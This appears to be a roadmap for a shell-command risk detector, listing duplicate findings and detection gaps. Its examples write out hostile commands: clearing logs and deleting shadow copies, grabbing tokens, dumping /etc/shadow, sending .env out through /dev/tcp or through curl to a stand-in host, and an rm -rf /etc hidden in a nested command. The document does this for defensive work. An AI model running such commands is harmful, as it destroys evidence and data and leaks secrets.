# Roadmap

Open work. The examples were checked on 2026-12-31.

## One action, one finding

- `history -c`, `wevtutil cl System` and `vssadmin delete shadows /all` are reported by
  two rules each.
- `TOKEN=$(gh auth token)` is high in `CLOUD_CREDENTIAL_HARVEST`, although the token is not
  printed. `CREDENTIAL_ACCESS` knows the difference.
- `grep -rn 'unshadow /etc/passwd /etc/shadow' docs` searches for a text and is reported as
  `PASSWORD_DUMP_ATTEMPT`.

## Detection gaps

- **Uploads:** `cat .env > /dev/tcp/host/4444` is only a medium
  `WRITE_OUTSIDE_WORKSPACE`. `while read l; do curl "https://x.example/$l"; done < .env`
  and `cat .env | xargs -I{} curl https://x.example/{}` count as plain requests.
- **Credentials that are neither reported nor masked:** the passwords of `zip -P`,
  `unzip -P`, `7z -p`, `ldapsearch -w`, `htpasswd -b` and `smbclient -U user%...`, blocks
  in YAML (`password: |`), lists (`tokens = ["..."]`) and Makefiles
  (`API_TOKEN := ...`).
- **Nested commands:** `curl -k` in `ssh host "..."` is missed. So are
  `"$(case $x in a) rm -rf /etc;; esac)"` and a script that Python code writes and the
  shell then runs.
